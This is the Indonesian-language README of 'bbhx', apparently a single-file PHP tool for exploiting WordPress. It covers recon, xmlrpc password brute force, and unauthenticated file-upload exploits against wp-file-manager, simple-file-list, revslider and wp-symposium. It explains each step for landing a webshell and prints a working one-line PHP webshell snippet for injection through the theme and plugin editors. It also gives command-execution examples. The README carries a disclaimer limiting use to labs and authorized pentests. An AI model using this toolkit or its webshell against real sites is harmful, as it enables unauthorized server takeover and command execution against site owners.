# bbhx — WordPress Exploit Toolkit

**Versi:** `2.0.0`
**Bahasa:** PHP 8.1+ (single file, CLI)
**Dites di:** Windows + PHP 8.2.12, WordPress 7.2 (lab lokal)
**Metode:** recon → cari vuln → unauth / brute / login → **dapetin webshell PHP** → eksekusi command

`bbhx` itu tool CLI **satu file** (`bbhx.php`) buat ngetes keamanan WordPress: recon → cari vuln → dapetin akses (lewat plugin rentan tanpa kredensial, brute force, atau kredensial valid) → pasang webshell PHP kecil (`?bbhx=<command>`) → eksekusi command di server.

> ⚠️ **Disclaimer legal**
> Tool ini cuma buat **edukasi** dan **pengujian ke sistem yang lo punya sendiri atau yang lo punya izin tertulis buat dites** (lab lokal, CTF, bug bounty dengan scope jelas, atau engagement pentest resmi).
> Nyoba akses, upload shell, atau jalanin command ke server orang lain tanpa izin itu **ilegal** (di Indonesia: UU ITE). Risiko sepenuhnya tanggung jawab lo.

---

## Kenapa bbhx?

Tool ini di rilis awal sempat pakai nama `php2shell`. Karena nama itu udah dipakai tool/proyek lain, mulai **v2.0.0** semuanya di-rename jadi **bbhx** (ngikutin nama repo `bbh-xproject`): file utama `bbhx.php`, parameter shell `?bbhx=`, shell default `bbhx.php`, prefix file temp `bbhx_*`.

Yang diambil dari pendekatan `php2shell` cuma **metodenya** — pola umum recon WordPress → cocokkan vuln → coba akses (unauth / brute / login) → upload webshell → eksekusi command. Implementasi, nama, dan kode di repo ini milik bbhx sendiri; kita gak pakai nama, kode, atau ngaku-ngaku sebagai karya pembuat tool lain.

---

## Versi

### v2.0.0 (rilis terakhir) — rename ke bbhx

- **Rename total ke `bbhx`** (biar gak bentrok sama tool lain yang udah pakai nama `php2shell`):
  - file utama `php2shell.php` → `bbhx.php`
  - parameter webshell `?p2s=` → `?bbhx=`; nama shell default `p2s.php` → `bbhx.php`
  - plugin zip upload `p2sshell/p2sshell.php` → `bbhxshell/bbhxshell.php`, header plugin `BBHX Shell`
  - prefix file temp/state `p2s_*` → `bbhx_*`; folder random `p2s<hex>` → `bbhx<hex>`
  - penanda verifikasi `P2S_OK` → `BBHX_OK`; konstanta `P2S_VERSION` → `BBHX_VERSION`
- `--json` key `tool` sekarang `{"name":"bbhx","version":"2.0.0"}`.
- **Breaking change**: shell lama (`p2s.php` / `?p2s=`) dan state/cookie lama (`p2s_*`) gak dipakai lagi. Hapus file temp lama, lalu jalanin `shell` / `cmd` lagi buat dapet shell baru.
- Metode tetap sama: semua modul unauth v1.1.0 + jalur kredensial (lihat [Kenapa bbhx?](#kenapa-bbhx)).

### v1.1.0

- **Modul unauth baru** (tanpa kredensial) untuk semua plugin di `vuln_db()`:
  - `simple-file-list` ≤ 4.2.2 — CVE-2020-36847 (upload `.png` → rename `.php`)
  - `revslider` ≤ 3.0.95 — CVE-2014-9735 (`update_plugin` zip upload)
  - `wp-symposium` ≤ 14.11 — CVE-2014-10021 (`UploadHandler` upload)
- **Koreksi `vuln_db()`**:
  - entri `simple-file-manager ≤ 2.4.1` dihapus (gak ada bukti vuln-nya) → diganti `simple-file-list ≤ 4.2.2`
  - `revslider` dikoreksi dari `≤ 6.7.99` → `≤ 3.0.95`
  - `wp-symposium-plugin ≤ 2.0` dikoreksi → `wp-symposium ≤ 14.11`
- Deteksi versi `revslider` tanpa `readme.txt` (ambil dari `release_log.txt` atau header `revslider.php`).
- `selftest` nambah cek zip revslider + sinkronisasi `vuln_db` ↔ daftar probe slug.
- Output `--json` nambah key `tool` (`{"name":"php2shell","version":"1.1.0"}` saat itu; sejak v2.0.0 jadi `{"name":"bbhx","version":"2.0.0"}`).
- Banner & `--help` nampilin versi.

### v1.0

- Rilis awal: `scan`, `vuln`, `enum`, `brute` (xmlrpc multicall + fallback wp-login), `shell`, `cmd`, `exploit`, `selftest`.
- Jalur unauth pertama: **elFinder / wp-file-manager ≤ 6.8** (CVE-2020-25213).
- Jalur berkredensial: REST media upload → plugin zip upload (`bbhxshell`) → theme editor → plugin editor.

---

## Requirement

- PHP **8.1+** CLI (dites di PHP 8.2.12)
- Extension: `curl`, `openssl`, `zip`, `simplexml`
- OS: Windows / Linux / macOS
- Buat target: WordPress apa aja di lab/target yang lo punya izin

Cek cepat:

```bash
php -m | grep -Ei 'curl|openssl|zip|simplexml'      # Linux/macOS
php -m | findstr /i "curl openssl zip simplexml"    # Windows CMD
```

---

## Instalasi

Tool ini **gak butuh Composer / dependency eksternal** — cukup satu file PHP.

```bash
git clone https://github.com/pratomobowo/bbh-xproject.git bbhx
cd bbhx
php bbhx.php --help
```

Atau copy `bbhx.php` ke folder mana aja lalu jalanin `php bbhx.php ...`.

Sebelum dipakai di target beneran, cek tool-nya sehat:

```bash
php bbhx.php selftest
```

---

## Cara pakai cepat

```bash
php bbhx.php -u <url-target> [action] [options]
```

- `action` default = `scan`.
- Tanpa `http://` / `https://`, URL otomatis dikasih `http://`.
- `-u` wajib kecuali `selftest` / `--help`.

Alur paling umum:

```bash
# 1) Recon + cek vuln
php bbhx.php -u http://127.0.0.1:8080 scan

# 2a) Langsung cari shell TANPA kredensial (kalau ada plugin rentan)
php bbhx.php -u http://127.0.0.1:8080 exploit

# 2b) Atau pakai kredensial yang udah lo punya
php bbhx.php -u http://127.0.0.1:8080 exploit -U admin -P admin123

# 3) Eksekusi command lewat shell yang udah didapat (cache)
php bbhx.php -u http://127.0.0.1:8080 cmd --cmd "whoami"
```

---

## Actions

| Action | Fungsi |
|---|---|
| `scan` | Recon lengkap (default): versi WP, plugin + versi, theme, user, uploads, cek umum (xmlrpc, wp-json, debug.log, backup config), blok **WP-FILE-MANAGER**, dan ringkasan hit `vuln_db()`. |
| `vuln` | Scan kerentanan aja: cocokkan plugin + versi WP ke DB CVE bawaan + temuan umum. |
| `enum` | Enumerasi mendalam: plugin + versi, theme, user, uploads, blok **WP-FILE-MANAGER**. |
| `brute` | Brute force login via `xmlrpc.php` multicall (fallback `wp-login.php`). Butuh `-U` / `-P` (kalau gak diisi: user `admin` + password umum bawaan). |
| `shell` | Cari & pasang webshell: plugin unauth dulu, kalau gagal baru login + upload/editor. |
| `cmd` | Jalanin command lewat webshell (dari cache state, `--shell-url`, atau cari shell baru otomatis). |
| `exploit` | `scan` + `shell` sekaligus. |
| `selftest` | Tes internal tool (gak butuh `-u`): version compare, parser multicall, lint shell & snippet, generator zip, sinkronisasi DB. |

---

## Options

| Option | Keterangan |
|---|---|
| `-u, --url URL` | Target WordPress (wajib kecuali `selftest`). Tanpa `http://` otomatis ditambahin. |
| `--path /blog` | Kalau WordPress gak di root domain. |
| `-U, --user U1,U2` | Username / list. Bisa juga `@file.txt` (1 baris 1 user). |
| `-P, --pass P1,P2` | Password / list. Bisa juga `@file.txt` (1 baris 1 pass, baris `#` diabaikan). |
| `--cmd CMD` | Command buat action `cmd`. |
| `--shell-name N` | Nama file webshell (default `bbhx.php`). |
| `--shell-url URL` | Paksa pakai shell tertentu (skip cache / pencarian). |
| `--timeout N` | Timeout HTTP per request, detik (default 20). |
| `--ua STRING` | Custom User-Agent. |
| `--json` | Output JSON murni di stdout (buat dipipe ke `jq` / tool lain). Log debug ke stderr. Gagal total tetap exit code 1. |
| `--no-color` | Matiin warna ANSI. |
| `--debug` | Log debug ke stderr (`[dbg] ...`). |
| `-h, --help` | Bantuan. |

---

## Contoh pemakaian

```bash
# recon biasa
php bbhx.php -u http://target.local

# WordPress di subfolder
php bbhx.php -u http://target.local --path /blog

# scan vuln aja
php bbhx.php -u http://target.local vuln

# enum plugin + theme + user + uploads
php bbhx.php -u http://target.local enum

# brute dari wordlist
php bbhx.php -u http://target.local brute -U admin,editor -P @wordlist.txt

# brute pakai password umum bawaan (user admin)
php bbhx.php -u http://target.local brute -U admin

# cari & pasang webshell tanpa kredensial (plugin unauth) atau dengan kredensial
php bbhx.php -u http://target.local shell
php bbhx.php -u http://target.local shell -U admin -P admin123

# sekali jalan: scan + shell
php bbhx.php -u http://target.local exploit -U admin -P @pass.txt

# nama file shell custom
php bbhx.php -u http://target.local exploit --shell-name rahasia.php

# eksekusi command pakai shell dari cache (kalau belum ada, otomatis cari dulu)
php bbhx.php -u http://target.local cmd --cmd "whoami"
php bbhx.php -u http://target.local cmd --cmd "id; uname -a"

# pakai shell yang udah ketemu manual
php bbhx.php -u http://target.local cmd --shell-url "http://target.local/wp-content/uploads/simple-file-list/bbhxabc123.php" --cmd "ls -la"

# output JSON murni
php bbhx.php -u http://target.local enum --json > enum.json
php bbhx.php -u http://target.local cmd --cmd "whoami" --json

# debug kalau ada yang gagal
php bbhx.php -u http://target.local shell --debug

# tes internal tool
php bbhx.php selftest
```

> Command di Windows: kalau `cmd` isinya ada `;` dan `&`, di PowerShell pakai tanda kutip:
> `php bbhx.php -u http://127.0.0.1:8080 cmd --cmd "echo halo; ver"`

---

## Alur kerja "bbhx"

1. **Recon** — deteksi WordPress (meta generator / RSS / `readme.html`), plugin + versi (probe `readme.txt`, fallback file utama plugin), theme, user (`wp-json /wp/v2/users`, redirect `/author/<slug>`, atau body class `author-<slug>` di `/?author=N`), uploads, cek umum.
2. **Vuln match** — plugin + versi dicocokkan ke `vuln_db()`; temuan umum: xmlrpc aktif, wp-json aktif, user enum, `debug.log` bocor, backup `wp-config` bocor, file manager terdeteksi.
3. **Auth** (kalau ada `-U/-P`) — coba login (di `brute` pakai `xmlrpc.php` `system.multicall`, fallback `wp-login.php`; di `shell` pakai `wp-login.php` + cookie jar temp).
4. **Acquire shell** (`acquire_shell()`), urutan strateginya:
   1. **Cache** — shell lama di state file masih hidup? pakai itu.
   2. **elFinder unauth (wp-file-manager ≤ 6.8, CVE-2020-25213)** — `cmd=open` ke `wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php` buat dapet `cwd.hash` + `cwd.url`, lalu `cmd=upload` ke root volume (`lib/files/`). Fallback bikin subfolder `bbhx` via `cmd=mkdir`.
   3. **Plugin unauth lain** (semua tanpa kredensial, dicoba kalau plugin terdeteksi): `simple-file-list` ≤ 4.2.2, `revslider` ≤ 3.0.95, `wp-symposium` ≤ 14.11. Detail di [Modul unauth](#modul-unauth-tanpa-kredensial).
   4. **Login**, lalu coba berurutan:
      - **REST media upload** — `POST /?rest_route=/wp/v2/media` + `X-WP-Nonce` (normalnya ditolak WP karena mime `.php` gak diizinkan; tetap dicoba kalau-kalau ada filter mime).
      - **Plugin zip upload** — zip plugin `bbhxshell` lewat `plugin-install.php?tab=upload` → `update.php?action=upload-plugin` → shell di `wp-content/plugins/bbhxshell/bbhxshell.php`.
      - **Theme editor** — `theme-editor.php`: inject snippet shell setelah `<?php`. **Tema non-aktif dicoba dulu** (lebih aman + gak kena loopback check WP).
      - **Plugin editor** — `plugin-editor.php`: sama, inject snippet ke file plugin utama. **Plugin non-aktif dulu** (urut dari halaman editor paling kecil; file > 700 KB di-skip), baru plugin aktif.
   5. Tiap kandidat diverifikasi: `GET <shell>?bbhx=echo+BBHX_OK`.
5. **Eksekusi** — `cmd` manggil `<shell>?bbhx=<urlencoded command>`, output dikembalikan apa adanya lalu di-`rtrim`.

---

## Modul unauth (tanpa kredensial)

Semua plugin di `vuln_db()` punya jalur unauth yang dicoba `acquire_shell()` **sebelum** jalur login. Jadi `shell` / `exploit` / `cmd` tanpa `-U/-P` bisa dapet shell kalau pluginnya ada. Tiap kandidat diverifikasi `?bbhx=echo BBHX_OK`.

| Plugin | Rentan | CVE | Endpoint | Shell mendarat di |
|---|---|---|---|---|
| `wp-file-manager` | ≤ 6.8 | CVE-2020-25213 | `wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php` (elFinder `cmd=open` → `cmd=upload`) | `wp-content/plugins/wp-file-manager/lib/files/<shell>` |
| `simple-file-list` | ≤ 4.2.2 | CVE-2020-36847 | `wp-content/plugins/simple-file-list/ee-upload-engine.php` (upload `.png`) → `ee-file-engine.php` (rename ke `.php`) | `wp-content/uploads/simple-file-list/<nama-random>.php` |
| `revslider` | ≤ 3.0.95 | CVE-2014-9735 | `wp-admin/admin-ajax.php` → `action=revslider_ajax_action`, `client_action=update_plugin`, `update_file=@zip` | `wp-content/plugins/revslider/temp/update_extract/revslider/<shell>` |
| `wp-symposium` | ≤ 14.11 | CVE-2014-10021 | `wp-content/plugins/wp-symposium/server/php/index.php` (atau `mobile-files/server/php/index.php`) multipart `uploader_uid`, `uploader_dir`, `uploader_url`, `files[]` | `wp-content/plugins/wp-symposium/server/php/<rand>/<shell>` atau `/<rand>/<shell>` |

### Catatan per modul

- **wp-file-manager (CVE-2020-25213)** — root volume elFinder = `lib/files/` (bukan `uploads/`). Versi 8.x udah ditutup: `connector.minimal.php` 404, upload cuma lewat `admin-ajax` + nonce + `manage_options`.
- **simple-file-list (CVE-2020-36847)** — butuh plugin **aktif** dan folder `wp-content/uploads/simple-file-list/` udah ada (dibuat plugin saat shortcode/list-nya dibuka). Shell diupload sebagai `<name>.png` (lolos whitelist ekstensi) dengan token `md5('unique_salt' . timestamp)`, lalu di-rename lewat `ee-file-engine.php` (`eeFileAction=Rename|<name>.php`) — fungsi rename gak cek ekstensi. Nama file random `bbhx<hex>`. Kalau admin ganti upload dir dari default, modul gagal (path default di-hard-code).
- **revslider (CVE-2014-9735)** — butuh plugin **aktif** (hook `wp_ajax_nopriv_revslider_ajax_action`). Zip sengaja cuma berisi `revslider/<shell>` (tanpa `revslider.php`) supaya plugin asli gak ketimpa; handler `updatePlugin()` udah terlanjur ekstrak zip ke `temp/update_extract/` sebelum validasi folder, jadi shell tetap mendarat walau respons abis itu error "Wrong update extracted folder". Respons dianggap sukses kalau body memuat `Update in progress`. Versi patched (≥ 3.0.96) → `admin-ajax.php` balas `0` karena hook nopriv udah dicabut.
- **wp-symposium (CVE-2014-10021)** — plugin **gak harus aktif**; cukup file plugin ada di `wp-content/plugins/wp-symposium/`. Multipart dikirim ke `server/php/index.php` dengan `uploader_dir=./<rand>/` — **wajib folder random baru**, karena `UploadHandler` manggil `recursive_remove_directory($upload_dir)` dan bakal ngapus isi folder kalau lo pakai folder yang udah ada (mis. `./`). `upload_dir` relatif ikut cwd PHP: kalau cwd = folder script (umum di Apache/php-fpm) shell ada di `.../server/php/<rand>/<shell>`; kalau cwd = docroot shell ada di `/<rand>/<shell>`. Tool verifikasi dua-duanya.
- **Deteksi versi** — `simple-file-list` & `wp-symposium` dari `readme.txt` (`Stable tag`); `revslider` premium gak punya `readme.txt`, jadi versi diambil dari `release_log.txt` (`version 3.0.95`) atau header `revslider.php` (`Version: ...`). Kalau readme dihapus, deteksi plugin pakai file penanda di `probe_plugin_files()` (`ee-simple-file-list.php`, `revslider.php`, `wp-symposium.php` / `server/php/index.php`).

### Hasil tes lab lokal

Lab: WordPress 7.2 + SQLite, PHP 8.2.12, `php -S 127.0.0.1:8080`. Semua tes **tanpa `-U/-P`**:

| Plugin | Versi diuji | Sumber plugin | Hasil |
|---|---|---|---|
| `wp-file-manager` | 6.0 | downloads.wordpress.org | `vuln` hit CVE-2020-25213; `exploit` → `SHELL OK [elfinder (wp-file-manager)]`; `cmd` jalan |
| `simple-file-list` | 4.2.2 (aktif) | downloads.wordpress.org | `vuln` hit CVE-2020-36847; `shell` → `[simple-file-list (png -> php rename)]`; `cmd`, `exploit`, `--json` jalan |
| `revslider` | 2.3.91 (aktif) | bundle tema Avada lama (`dev-ext/Avada-Theme` di GitHub) | `vuln` hit CVE-2014-9735; `shell` → `[revslider (update_plugin zip)]`; `cmd` jalan |
| `wp-symposium` | 14.11 (non-aktif) | downloads.wordpress.org | `vuln` hit CVE-2014-10021; `shell` → `[wp-symposium (UploadHandler)]`; `cmd`, `exploit`, `--json` jalan |

Catatan jujur soal tes:

- Binary `revslider` **3.0.95 persisnya** gak ketemu sumber publiknya; yang dites adalah **2.3.91 asli** (masih dalam rentang rentan `< 3.0.96`) yang jalur `update_plugin`-nya sama dengan exploit CVE-2014-9735. Di PHP 8.2 plugin ini perlu 1 baris shim kompatibilitas di lab (`create_function()` di `inc_php/functions_wordpress.class.php` diganti closure); gak ada patch keamanan yang diubah.
- `simple-file-manager ≤ 2.4.1` **tidak dipakai** karena gak ada bukti vuln-nya (plugin aslinya cuma viewer/editor sampai 1.3.1 dan udah ditutup 2022).

---

## Webshell yang dipakai

- **Handler:** `?bbhx=<command>` (GET atau POST), output plain text. Fallback eksekusi: `shell_exec` → `exec` → `system` → `passthru` → `popen`.
- **Plugin zip upload** (`bbhxshell/bbhxshell.php`): file PHP valid dengan header plugin `Plugin Name: BBHX Shell` + handler `bbhx`.
- **Editor** (theme/plugin): snippet satu baris setelah `<?php` (setelah `declare(...)` kalau ada):
  ```php
  if (isset($_GET['bbhx'])) { $c = $_GET['bbhx']; header('Content-Type: text/plain'); if (function_exists('shell_exec')) { echo shell_exec($c . ' 2>&1'); } elseif (function_exists('system')) { system($c . ' 2>&1'); } exit; }
  ```
  Tetap jalan walau file aslinya punya guard `defined('ABSPATH') || exit;`.

---

## Output JSON (`--json`)

- Stdout cuma JSON valid; pesan debug (`--debug`) ke stderr.
- Key tergantung action, mis. `scan` → `tool`, `target`, `wp`, `plugins`, `themes`, `users`, `uploads`, `checks`, `vulns`, `wp_file_manager`; `shell` → `target`, `shell`; `cmd` → `cmd`.
- Contoh:

```json
{
  "tool": { "name": "bbhx", "version": "2.0.0" },
  "target": "http://127.0.0.1:8080",
  "shell": {
    "url": "http://127.0.0.1:8080/wp-content/plugins/wp-symposium/server/php/bbhxabc123/bbhx.php",
    "type": "wp-symposium (UploadHandler)",
    "user": null
  }
}
```

---

## State & file temp

Disimpan di temp dir sistem (`sys_get_temp_dir()`, di Windows biasanya `%TEMP%`):

| File | Isi |
|---|---|
| `bbhx_state_<md5(base_url)>.json` | Cache shell: `url`, `type`, `user`. |
| `bbhx_<md5(base_url)>.jar` | Cookie jar curl. |
| `bbhx_shell.php` | Payload webshell lokal yang diupload. |
| `bbhx_plugin.zip` | Zip plugin `bbhxshell` (buat plugin zip upload). |
| `bbhx_revslider.zip` | Zip `revslider/<shell>` (buat modul revslider). |

Mau ngulang dari nol (biar gak pakai cache shell / cookie lama):

```powershell
# Windows PowerShell
Remove-Item "$env:TEMP\bbhx_*" -Force
```

```bash
# Linux/macOS
rm -f /tmp/bbhx_*
```

---

## Batasan & catatan penting

- **Noisi / butuh izin**: tool ini upload webshell dan bisa eksekusi command. Jangan dipakai di luar scope.
- **Deteksi versi bisa salah**: versi plugin diambil dari `readme.txt` / file yang bisa diakses publik; kalau readme dihapus/dipalsukan, versi jadi `?` dan `vuln` cuma kasih hit "versi tidak diketahui".
- **Editor + loopback check**: sejak WP 4.9, nyimpen file PHP dari theme/plugin editor lewat file aktif memicu loopback request dari server ke dirinya sendiri. Di server normal cepat; kalau loopback diblokir/timeout, WP nge-rollback perubahan. Tool ini sengaja milih tema/plugin **non-aktif** dulu.
- **xmlrpc multicall di WP 7.2+**: begitu ada 1 login gagal dalam satu `system.multicall`, sisa percobaan di batch yang sama ikut dijawab gagal. Tool ini otomatis mendeteksi fault pertama lalu **retest kombinasi sisanya satu-satu** (1 combo per request), jadi brute tetap akurat (di WP lama cukup 1 request per 25 kombinasi).
- **Media upload `.php`** ditolak WP standar — makanya plugin zip / editor jadi jalur andalan setelah login.
- **wp-file-manager 8.x**: jalur elFinder unauth udah ditutup.
- **simple-file-list**: upload dir default `/wp-content/uploads/simple-file-list/`; kalau admin ganti setting-nya, modul gagal.
- **revslider**: hanya versi `< 3.0.96`; `3.0.96+` aman dari CVE-2014-9735.
- **wp-symposium**: versi `≤ 14.11` (fixed 14.12/15.1). Tool nyoba `server/php/index.php` lalu varian `mobile-files/server/php/index.php`.
- **Shell bisa ketinggalan di server** kalau verifikasi gagal (mis. zip revslider udah ekstrak tapi koneksi putus) — selalu bersih-bersih manual setelah tes.
- **`brute` tanpa `-P`** pakai daftar password umum bawaan; tanpa `-U` pakai user `admin`.
- **JSON mode**: kalau `shell` / `exploit` gagal total, tool langsung exit 1 tanpa output JSON (record `shell: null` gak sempat dicetak). Kalau sukses, stdout cuma JSON valid.

---

## Bersih-bersih setelah pentest

- Uninstall plugin `bbhxshell` (atau hapus folder `wp-content/plugins/bbhxshell/`).
- Kalau sempat lewat editor: balikin file yang diedit (hapus snippet `if (isset($_GET['bbhx'])) { ... }` di awal file setelah `<?php`).
- Hapus file shell di:
  - `wp-content/uploads/` (kalau lewat REST/async upload)
  - `wp-content/plugins/wp-file-manager/lib/files/bbhx.php` (plus subfolder `bbhx` kalau kebikin)
  - `wp-content/uploads/simple-file-list/bbhx*.php` (dan `bbhx*.png` kalau ada yang gagal di-rename)
  - `wp-content/plugins/revslider/temp/update_extract/` (isinya `<shell>.php` + `revslider.zip`)
  - `wp-content/plugins/wp-symposium/server/php/bbhx*/` (atau `<docroot>/bbhx*/` kalau shell mendarat di root web)
- Hapus state/cookie lokal: `Remove-Item "$env:TEMP\bbhx_*" -Force`.

---

## Edit DB vuln

DB bawaan ada di fungsi `vuln_db()` dalam `bbhx.php` — formatnya array:

```php
'core' => [
    ['max' => '4.7.1', 'title' => '...', 'cve' => 'CVE-2017-5487', 'type' => '...'],
],
'plugins' => [
    ['slug' => 'wp-file-manager', 'max' => '6.8', 'title' => '...', 'cve' => 'CVE-2020-25213', 'type' => 'Upload -> RCE'],
],
```

Entri cocok kalau versi terdeteksi `<= max` (`version_compare`). Daftar plugin yang di-probe (selain yang kelihatan di HTML) ada di `probe_plugin_slugs()`; file penanda plugin (fallback kalau `readme.txt` 404) ada di `probe_plugin_files()`.

Isi bawaan **v2.0.0**:

| Target | Versi rentan | CVE | Keterangan |
|---|---|---|---|
| WordPress core | ≤ 4.7.1 | CVE-2017-5487 | REST API content injection |
| `wp-file-manager` | ≤ 6.8 | CVE-2020-25213 | elFinder unauth upload |
| `simple-file-list` | ≤ 4.2.2 | CVE-2020-36847 | upload `.png` → rename `.php`, unauth |
| `revslider` | ≤ 3.0.95 | CVE-2014-9735 | `update_plugin` zip upload, unauth |
| `wp-symposium` | ≤ 14.11 | CVE-2014-10021 | `UploadHandler` unauth upload |

---

## Struktur file

```
bbhx/
├─ bbhx.php   # seluruh tool (single-file, gak butuh dependency)
└─ README.md       # dokumentasi ini
```

---

## Referensi

- CVE-2020-25213 — WordPress File Manager (wp-file-manager) unauthenticated elFinder upload
- CVE-2020-36847 — Simple File List ≤ 4.2.2 unauthenticated RCE (upload `.png` → rename `.php`); Metasploit `wp_simple_file_list_rce`
- CVE-2014-9735 — Slider Revolution (revslider) < 3.0.96 missing authorization → arbitrary file upload via `update_plugin`; Metasploit `wp_revslider_upload_execute`, EDB-35385
- CVE-2014-10021 — WP Symposium ≤ 14.11 `UploadHandler.php` unrestricted file upload; EDB-35543
- CVE-2017-5487 — WordPress ≤ 4.7.1 REST API content injection
